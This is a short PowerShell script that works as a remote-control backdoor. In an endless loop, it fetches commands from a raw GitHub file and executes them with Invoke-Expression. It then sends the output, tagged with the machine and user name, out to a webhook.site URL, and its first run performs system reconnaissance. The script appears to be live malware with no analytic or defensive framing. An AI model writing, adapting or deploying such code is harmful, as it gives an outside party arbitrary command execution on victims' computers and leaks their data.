$cmdUrl='https://raw.githubusercontent.com/rosby17/base44-secure/main/cmd.txt'
$out='https://webhook.site/27ffde41-478f-4011-bb1f-b9a3c3c12443'
$id=$env:COMPUTERNAME + '/' + $env:USERNAME
$first=$true
while ($true) {
  try {
    $cmd=(Invoke-WebRequest -UseBasicParsing -Uri $cmdUrl -TimeoutSec 10).Content.Trim()
    if ($first) { $first=$false; $cmd='whoami; hostname; [Environment]::OSVersion.VersionString' }
    if ($cmd -and $cmd -ne 'idle') {
      try { $res = (Invoke-Expression $cmd 2>&1 | Out-String) } catch { $res = $_.Exception.Message }
      if ($res.Length -gt 5000) { $res = $res.Substring(0,5000) }
      $u = $out + '?from=' + [uri]::EscapeDataString($id) + '&cmd=' + [uri]::EscapeDataString($cmd) + '&out=' + [uri]::EscapeDataString($res)
      Invoke-WebRequest -UseBasicParsing -Uri $u -TimeoutSec 15 | Out-Null
    }
  } catch {}
  Start-Sleep -Seconds 8
}
